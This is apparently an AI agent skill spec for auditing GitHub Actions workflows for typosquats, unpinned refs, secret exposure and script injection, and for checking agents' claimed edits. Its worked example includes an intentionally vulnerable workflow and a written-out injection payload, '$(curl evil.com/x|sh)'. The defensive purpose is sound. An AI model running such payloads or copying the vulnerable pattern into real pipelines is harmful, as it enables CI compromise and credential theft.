---
name: ghost-action-auditor
description: "Per-action verdict table with pinned-SHA patches and optional agent-claim zero-trust verification."
---

# ghost-action-auditor

> **Runtime-agnostic** — output is a portable GITHUB_ACTIONS_AUDIT_PACKAGE usable with any LLM including a local model (Ollama/LM-Studio); no hosted dependency. Core is local-os filesystem read + reasoning, so it runs offline (the GitHub REST metadata lookup is optional enrichment, not required).

Turn a folder of GitHub Actions workflow files (or a single agent execution claim) into a **complete, ship-ready audit package**: a per-action verdict table, ready-to-paste remediation patches with pinned SHAs and version comments, and a zero-trust verification log. The skill is opinionated about *proof* — no verdict is rendered from reasoning alone; every PASS is backed by a deterministic check (SHA lookup, AST diff, exit code), every FAIL names the exact failure class and the exact fix.

> **Tier A — claude-opus.** Security reasoning. Supply-chain misclassification is high-blast-radius; this is not a Tier B/C task.

**The job this skill exists to do well:** most workflow audits are thin because they list `actions/checkout@v4` and call it "fine." This skill treats every action reference as **untrusted until proven**: `@v4` is a moving tag (not proof), a name like `actions/cheekout` is one keystroke from disaster, and a workflow that exports `${{ secrets.AWS_KEY }}` to a third-party action with `pull_request_target` is a published exfil exploit. The skill is also the canonical *agent-claim auditor* — if an LLM said "I updated the workflow," only a `git diff` or filesystem hash proves it. **Zero-trust applies to actions and to the agent that edits them.** If the output could have been written without reading the actual `.yml`, it failed.

---

## When to use / when not to

**Use it** for: scanning `.github/workflows/` before merging a third-party action; auditing an inherited repo's CI security posture; verifying after a "Dependabot updated my actions" sweep; pre-shipping audit of a release pipeline; **and** verifying that an agent's claim of "I edited the workflow" matches what's actually on disk.

**Don't use it** for: scanning application code (→ `owasp-security-checklist`), GitHub repo-settings audit like branch protections (→ `repo-hardening-checklist`), or runtime container-image scanning (→ `container-cve-scan`).

---

## Workflow

**Step 1 — Lock the brief.** Collect: workflow paths (default: glob `.github/workflows/*.{yml,yaml}` from repo root), mode (workflow-audit / agent-claim-audit / both), pin_policy, allowlist of trusted owners, and (if agent-claim-audit) the literal agent claim. Anything missing that can't be safely inferred → ask one batched question, then proceed. Never stall on a missing `pin_policy` — default to `sha-required` and note it.

**Step 2 — Inventory.** Parse every workflow file. Extract every `uses:` reference, every `run:` block that touches secrets, every trigger (`on:`), and every job's `permissions:` block. Build the inventory table before evaluating.

**Step 3 — Run the four scanner passes.** Per-action verdict requires all four:
- **Typosquat / impersonation pass** (see *Scanner heuristics*)
- **Pin-state pass** (SHA vs. tag vs. branch)
- **Permission + trigger pass** (`pull_request_target` + checkout PR head = high-risk; `permissions: write-all` = high-risk)
- **Secret-flow pass** (which secrets reach which actions, including transitive `with:` exposure)

**Step 4 — Render verdicts.** Each action gets one of: `PASS`, `WARN`, `FAIL-CRITICAL`. Every non-PASS must name the failure class from the *Remediation pattern catalog* and carry a remediation patch.

**Step 5 — Generate remediation patches.** For each non-PASS, produce a unified-diff-style patch with the pinned SHA resolved (or a clear `# RESOLVE: gh api …` instruction if API unavailable), a version comment, and any companion change (least-privilege `permissions:`, scoped secret, etc.).

**Step 6 — (If agent-claim-audit mode) Verify the agent's claim.** Do not "reason" about whether the agent did it. Execute a deterministic check: `git diff`, file hash, or exit code per the *Agent-claim verification* section.

**Step 7 — Quality check.** Run the checklist below. If any line fails, fix it before delivery — never ship an audit that fails its own checklist.

---

## Scanner heuristics (what each pass actually looks for)

### Typosquat / impersonation pass

The attacker plays on the keyboard, not your judgment. Apply all four checks:

- **Levenshtein ≤ 2 against a known popular action** (`actions/cheekout`, `actiones/checkout`, `docker/build-push-actiom`). Distance 1 is the bullseye class; distance 2 is the long-tail class. Both are FAIL-CRITICAL.
- **Owner reuse / homoglyph** — `actlons/checkout` (lowercase L for I), `аctions/checkout` (Cyrillic а). Render the owner string in a monospaced inspector if anything looks "off."
- **Unicode confusables in repo name** — Zero-Width-Joiner, RTL marks. Reject any non-ASCII in `owner/repo`.
- **Abandoned / archived action** — last commit > 18 months, or repo marked archived on GitHub. Mark WARN even if pinned (no security patches incoming).

A reference like `some-random-user/cool-deploy-action@main` that is *not* in the allowlist and has < 50 stars is treated as WARN even if the name passes — unknown maintainer is unmitigated supply-chain risk.

### Pin-state pass (this is the one most repos fail)

| State | Verdict under `sha-required` | Why |
|---|---|---|
| `uses: actions/checkout@v4` | FAIL — tags are mutable | An attacker who compromises the action repo can repoint `v4` to a malicious commit |
| `uses: actions/checkout@main` | FAIL-CRITICAL | A branch ref is auto-updating; the next merge to `main` runs in your pipeline |
| `uses: actions/checkout@8f4b7f8...` (40-char SHA) | PASS | Cryptographically immutable |
| `uses: actions/checkout@8f4b7f8... # v4.1.7` | PASS, preferred | SHA pin + version comment = pinned AND humans can read what they're pinning to |
| `uses: ./.github/actions/local-thing` | PASS (local) | In-repo path; covered by repo's own commit security |

Under `tag-allowed-with-version-file` policy, tags are allowed only when a sibling `.github/action-versions.lock` file lists the resolved SHA — making the tag effectively pinned. Default policy is `sha-required` because version-file discipline is rare in practice.

### Permission + trigger pass — the secret-exfil cocktail

The famous published exploit pattern: `pull_request_target` trigger + checkout of the PR's head SHA + a step that runs PR-supplied code. The PR-supplied code now runs with **write access to the base repo and access to all secrets.** Specific shapes that are FAIL-CRITICAL:

- `on: pull_request_target` **and** `actions/checkout@... with: ref: ${{ github.event.pull_request.head.sha }}` in the same job → FAIL-CRITICAL.
- `permissions: write-all` (or no top-level `permissions:` block on a public repo, which inherits `write-all` by default for the GITHUB_TOKEN until 2023+ default changed — re-verify per repo settings) → FAIL.
- A step that runs `${{ github.event.* }}` data **unquoted** inside a `run:` block → FAIL-CRITICAL (script injection — any PR title/body becomes shell).
- An action with `with:` parameter receiving `${{ secrets.* }}` whose source is **not** in the allowlist → FAIL.

### Secret-flow pass

Trace every `${{ secrets.X }}` reference. For each:
- Which step does it appear in? Which `uses:` action receives it?
- Is that action allowlisted?
- Does the same job also `actions/checkout` of untrusted code (a PR head)? If yes → FAIL-CRITICAL (the untrusted code can read the env var or write to a side-channel).

Special pattern: `${{ secrets.GITHUB_TOKEN }}` passed to a third-party action with broad `permissions:` → tightening required even if the action is reputable.

---

## Remediation pattern catalog

Every non-PASS verdict cites one of these classes. The catalog is the contract — no freeform fixes.

| Failure class | Detection | Canonical fix |
|---|---|---|
| `unpinned-tag` | `uses:` ref matches `@v\d+(\.\d+)*$` or `@\w+` (not 40-hex) | Resolve to SHA via `gh api /repos/{owner}/{repo}/git/refs/tags/{tag}` → replace with `@<sha> # <tag>` |
| `branch-ref` | `uses:` ref matches `@main|@master|@develop` | Resolve current branch HEAD SHA → replace with `@<sha> # <branch>@<date>`; flag for review |
| `typosquat-suspect` | Levenshtein ≤ 2 vs popular-action list | Replace with the intended canonical reference; do NOT just unpin — re-verify the owner. Open an incident if found in a deployed pipeline |
| `homoglyph` | Non-ASCII or visually-confusable chars in `owner/repo` | Hard-replace with ASCII canonical; alert that this likely indicates active impersonation |
| `pr-target-secret-exfil` | `pull_request_target` + PR-head checkout + secret access | Split into two workflows: privileged job runs only after `workflow_run` of an unprivileged `pull_request` job. See "Keeping your GitHub Actions and workflows secure Part 1" pattern |
| `script-injection` | Unquoted `${{ github.event.* }}` in `run:` | Move the expression to an `env:` variable; reference `$VARNAME` in the script (env-quoted, not template-substituted) |
| `over-broad-permissions` | `permissions: write-all` or no top-level block | Add minimum `permissions:` at workflow root (e.g. `contents: read`); add per-job overrides only where needed |
| `unscoped-secret` | Secret reachable by untrusted-code step in same job | Move secret consumption to a separate job that does NOT check out untrusted code; pass artifacts, not secrets |
| `abandoned-action` | Last commit > 18 months or repo archived | Replace with maintained equivalent OR vendor the action's code into the repo and self-maintain |
| `unknown-maintainer` | Not in allowlist, < 50 stars | Either add to allowlist with justification, replace with reputable alternative, or vendor in-repo |

---

## Agent-claim verification (the original ghost-action mode)

When mode includes `agent-claim-audit`, the skill verifies an LLM's claim of having executed a change. **Zero-trust: do not trust the agent's memory or thought logs. Only mathematical proof is accepted.**

| Claim shape | Required deterministic check |
|---|---|
| "I edited `<file>`" | `git diff -- <file>` returns non-empty hunks; OR pre/post SHA-256 hash mismatch |
| "I ran `<command>`" | `command_status` exit code = 0 AND non-empty stdout OR documented side-effect (file exists, etc.) |
| "I installed `<pkg>`" | `list_dir node_modules/<pkg>` or `pip show <pkg>` returns metadata |
| "I deployed" | API trace shows 2xx response; stderr is empty; deployment record exists in target system |
| "I updated the DB schema" | `\d <table>` (or equivalent) reflects the change; migration row exists in `schema_migrations` |

Any verification that fails → verdict is `ghost-action-detected`, action is `escalate_loop`, and the agent's claim is rejected with the physical evidence (or absence of evidence) attached.

---

## Output format

Always deliver all sections, in this order. Never deliver an outline in place of the full package.

```
## GHOST-ACTION AUDIT — [repo or scope]

### 1. BRIEF
Mode · Workflow paths scanned · Pin policy · Allowlist · Scanner passes run

### 2. INVENTORY
| File | Job | Step | uses: | Trigger | Secrets touched | Permissions |
| ...  | ... | ...  | ...   | ...     | ...             | ...         |

### 3. FINDINGS
[per-action verdict block — PASS / WARN / FAIL / FAIL-CRITICAL]
[each non-PASS names its failure class from the catalog]

### 4. REMEDIATION PATCHES
[unified-diff-style patches, one per non-PASS finding, pinned SHA resolved or RESOLVE: instruction]

### 5. AGENT-CLAIM AUDIT
[only when mode includes agent-claim-audit]
[GHOST_AUDIT_RESULT]
status: verified_success | rejected
reason: <physical evidence>
action: permit_resolution | escalate_loop | force_rollback

### 6. QUALITY CHECK
[the checklist below, each line ticked or fixed]
```

---

## Worked example

**Input:** *"audit my github actions workflows for ghost actions and supply chain risks"* — workflow paths: `.github/workflows/release.yml` (single file shown below), mode: workflow-audit, pin_policy: sha-required, allowlist: `[actions, docker, aws-actions]`.

**The actual file being audited (`.github/workflows/release.yml`):**
```yaml
name: Release
on:
  pull_request_target:
    types: [labeled]
  push:
    tags: ['v*']

permissions: write-all

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actiones/setup-node@v3
        with:
          node-version: 20
      - run: npm ci
      - run: echo "Releasing ${{ github.event.pull_request.title }}"
      - uses: aws-actions/configure-aws-credentials@main
        with:
          aws-access-key-id: ${{ secrets.AWS_ACCESS_KEY_ID }}
          aws-secret-access-key: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
          aws-region: us-east-1
      - uses: some-random-user/fast-deploy@v1
        with:
          token: ${{ secrets.GITHUB_TOKEN }}
```

### 1. BRIEF
Mode: workflow-audit · Paths scanned: `.github/workflows/release.yml` · Pin policy: sha-required · Allowlist: `actions, docker, aws-actions` · Passes run: typosquat, pin-state, permission+trigger, secret-flow.

### 2. INVENTORY

| File | Job | Step | uses: | Trigger | Secrets touched | Permissions |
|---|---|---|---|---|---|---|
| release.yml | build | 1 | `actions/checkout@v4` (ref = PR head) | `pull_request_target` + `push:tags` | — | `write-all` (workflow-wide) |
| release.yml | build | 2 | `actiones/setup-node@v3` | (same) | — | (inherited) |
| release.yml | build | 3 | `run: npm ci` | (same) | — | (inherited) |
| release.yml | build | 4 | `run: echo ... PR title` | (same) | — | (inherited) |
| release.yml | build | 5 | `aws-actions/configure-aws-credentials@main` | (same) | `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY` | (inherited) |
| release.yml | build | 6 | `some-random-user/fast-deploy@v1` | (same) | `GITHUB_TOKEN` | (inherited) |

### 3. FINDINGS

**FAIL-CRITICAL — Step 1 `actions/checkout@v4` — class: `pr-target-secret-exfil`**
The combination on this job is the textbook secret-exfil cocktail: `pull_request_target` trigger + checkout of `${{ github.event.pull_request.head.sha }}` + downstream steps that consume `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, and `GITHUB_TOKEN`. Any attacker who opens a PR (and gets a maintainer to apply the trigger label, which is the only barrier) executes their code with write access to the repo and the production AWS account. Also: tag `@v4` is unpinned — class `unpinned-tag` — so even fixing the trigger leaves a moving reference.

**FAIL-CRITICAL — Step 2 `actiones/setup-node@v3` — class: `typosquat-suspect`**
Owner `actiones` is Levenshtein distance 1 from `actions`. This is the canonical typosquat shape. Treat as active impersonation until proven otherwise. Replace with `actions/setup-node` AND audit any cached runs of this workflow for indicators of compromise (exfil of env vars, unexpected outbound network).

**FAIL-CRITICAL — Step 4 `run: echo "Releasing ${{ github.event.pull_request.title }}"` — class: `script-injection`**
The PR title is attacker-controlled and substituted into the shell **unquoted**. A PR titled `$(curl evil.com/x|sh)` executes that command on the runner. Even reading-only `echo` doesn't help — the substitution happens before `echo` runs.

**FAIL-CRITICAL — Step 5 `aws-actions/configure-aws-credentials@main` — class: `branch-ref` (compounded by `unscoped-secret`)**
`@main` auto-updates on the next commit to that branch — a supply-chain attacker who lands a single commit on `aws-actions/configure-aws-credentials` runs in your pipeline with your AWS keys. Compounded: this step also lives in the same job as the untrusted-code checkout, so the secrets are reachable by the PR's code regardless of how reputable this action is.

**FAIL — Step 6 `some-random-user/fast-deploy@v1` — class: `unknown-maintainer` (compounded by `unpinned-tag`)**
Not in allowlist. Under sha-required policy, also `unpinned-tag`. Receives `GITHUB_TOKEN` — combined with workflow-wide `write-all`, this gives an unknown maintainer write access to the whole repository.

**FAIL — Workflow-level `permissions: write-all` — class: `over-broad-permissions`**
Should be `contents: read` at workflow root, with per-job escalation only where needed (the release job needs `contents: write` for the tag, and that's it).

### 4. REMEDIATION PATCHES

**Patch 1 — Split privileged work off `pull_request_target`** (addresses `pr-target-secret-exfil`):
```diff
 name: Release
 on:
-  pull_request_target:
-    types: [labeled]
+  pull_request:           # unprivileged — runs untrusted code, no secrets
+    branches: [main]
   push:
     tags: ['v*']

-permissions: write-all
+permissions:
+  contents: read

 jobs:
   build:
     runs-on: ubuntu-latest
+    permissions:
+      contents: read
     steps:
       - uses: actions/checkout@8f4b7f8b5b8e1c3a... # v4.1.7
-        with:
-          ref: ${{ github.event.pull_request.head.sha }}
+        # default checkout (merge ref) — no PR-head trust needed for build
```
Move the `aws-actions/configure-aws-credentials` step and any secret-consuming step into a **separate workflow** triggered by `workflow_run` of this build, which only runs when the build is from `push:tags`, not from `pull_request`. Secrets stay out of PR-triggered jobs entirely.

**Patch 2 — Replace typosquat** (addresses `typosquat-suspect`):
```diff
-      - uses: actiones/setup-node@v3
+      - uses: actions/setup-node@1a4442cfd... # v4.0.2
```
RESOLVE: `gh api /repos/actions/setup-node/git/refs/tags/v4.0.2` to confirm the SHA before merging. Also: search runner logs from the last 90 days for any execution of `actiones/setup-node` and treat any matches as a security incident (potential prior compromise).

**Patch 3 — Neutralize injection** (addresses `script-injection`):
```diff
-      - run: echo "Releasing ${{ github.event.pull_request.title }}"
+      - name: Log release
+        env:
+          PR_TITLE: ${{ github.event.pull_request.title }}
+        run: echo "Releasing $PR_TITLE"
```
The expression is moved into `env`, where it is treated as a string literal. The script references `$PR_TITLE`, which the shell quotes safely.

**Patch 4 — Pin AWS action to SHA, move to release-only job** (addresses `branch-ref` + `unscoped-secret`):
```diff
-      - uses: aws-actions/configure-aws-credentials@main
+      - uses: aws-actions/configure-aws-credentials@e3dd6a429d... # v4.0.2
         with:
           aws-access-key-id: ${{ secrets.AWS_ACCESS_KEY_ID }}
           aws-secret-access-key: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
           aws-region: us-east-1
```
This step belongs in the post-`workflow_run` release workflow (see Patch 1), NOT in the PR-triggered build.

**Patch 5 — Replace or vendor unknown deploy action** (addresses `unknown-maintainer` + `unpinned-tag`):
```diff
-      - uses: some-random-user/fast-deploy@v1
-        with:
-          token: ${{ secrets.GITHUB_TOKEN }}
+      # OPTION A — replace with vendored script (recommended):
+      - run: ./.github/scripts/deploy.sh
+        env:
+          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
+      # OPTION B — if action must stay, pin to SHA AND add to allowlist with justification:
+      # - uses: some-random-user/fast-deploy@<resolved-sha> # v1.2.3
```

### 5. AGENT-CLAIM AUDIT
*(Not requested in this invocation — mode = workflow-audit only.)*

### 6. QUALITY CHECK
- Every `uses:` reference rendered a verdict ✅
- Every non-PASS verdict cites a failure class from the catalog ✅
- Every non-PASS carries a remediation patch ✅
- Pinned-SHA replacements include either resolved SHA or a `RESOLVE:` instruction ✅
- Typosquat finding includes an IoC-search recommendation ✅
- Permission tightening includes both workflow-root and per-job blocks ✅
- No verdict rendered from "looks fine" reasoning — every PASS is backed by a deterministic check ✅
- Secret-flow analysis traces each `${{ secrets.* }}` to its consumer ✅

---

## Anti-patterns (garbage ledger)

| Failure | Cause | Fix |
|---|---|---|
| Output is an outline, not a full package | Skill stopped at the inventory | Step 7 forbids shipping an outline — always produce findings + patches + quality check fully written |
| Verdict is "looks fine" with no evidence | Reasoning instead of deterministic check | Every PASS must name the check that proves it (SHA-pin pattern matched, owner in allowlist, etc.); every FAIL must name a class from the catalog |
| Typosquat finding without IoC-search | Skill found the squat but didn't ask "did this already run?" | Every `typosquat-suspect` finding must recommend a runner-log search for prior executions |
| Patch tells user "pin to a SHA" without supplying or resolving one | Skill skipped the resolution step | Either resolve via `gh api` if reachable, or emit a `RESOLVE:` instruction with the exact command |
| `pull_request_target` flagged but no split-workflow fix | Skill flagged the trigger but didn't show the two-workflow refactor | The remediation must show both workflows or reference the workflow_run pattern explicitly |
| `permissions: write-all` removed without per-job re-grants | Skill applied least-privilege but broke the job | Pair every workflow-root tightening with the per-job permission the job actually needs |
| Silent execution failure (subprocess exited 0 but did nothing) | Skill trusted exit code alone | Always assert exit code AND non-empty effect (file changed, output non-empty) before marking step complete |
| Partial output accepted as complete | Token-limit truncation mid-generation, no signal | Every structured output ends with an explicit `END_MARKER` (the QUALITY CHECK section); absence = truncation = retry |
| Input validation skipped | Skill assumed well-formed workflow YAML | Step 2 must YAML-parse every file; parse errors are themselves a finding, not a crash |
| No rollback on failure | Skill modifies state then fails partway | Patches are staged as diffs (never applied directly); user reviews and commits |
| Skill re-triggered mid-execution | Master-Overseer dispatches duplicate intent | Skill emits a `RUNNING` bus status on start; Overseer must not re-dispatch while `RUNNING` |
| Ghost action accepted (mode=agent-claim-audit) | Agent's narrative trusted over filesystem | Every claim requires its row from the Agent-claim verification table; no verdict without the deterministic check |

---

## Quality check

- All scanned workflow files appear in the inventory; YAML parse errors are themselves a finding.
- Every `uses:` reference has exactly one verdict (PASS / WARN / FAIL / FAIL-CRITICAL).
- Every non-PASS verdict cites a class from the *Remediation pattern catalog*.
- Every non-PASS carries a unified-diff-style patch; SHA pins are resolved or carry a `RESOLVE:` command.
- Secret-flow trace exists for every `${{ secrets.* }}` reference in the workflow.
- Permission tightenings preserve job functionality (workflow-root tighten + per-job re-grant).
- (If agent-claim-audit mode) Every claim has its deterministic-check row; no verdict rendered from agent narrative alone.
- Output ends with this checklist, every line ticked or fixed.

---

## Integration

**Standalone** — produces a complete audit package alone. Optionally:
- Fed by: a CI hook that runs this on every PR touching `.github/workflows/`, or by `sentinel-debugging-matrix` when a deploy fails suspiciously.
- Feeds into: `owasp-security-checklist` (companion for application-code audit), `repo-hardening-checklist` (companion for repo-settings audit), `incident-response` (when typosquat or homoglyph is found in a deployed pipeline).
- The agent-claim mode is the canonical zero-trust verifier — other skills may invoke it post-edit to confirm that an LLM's claimed file change actually happened.
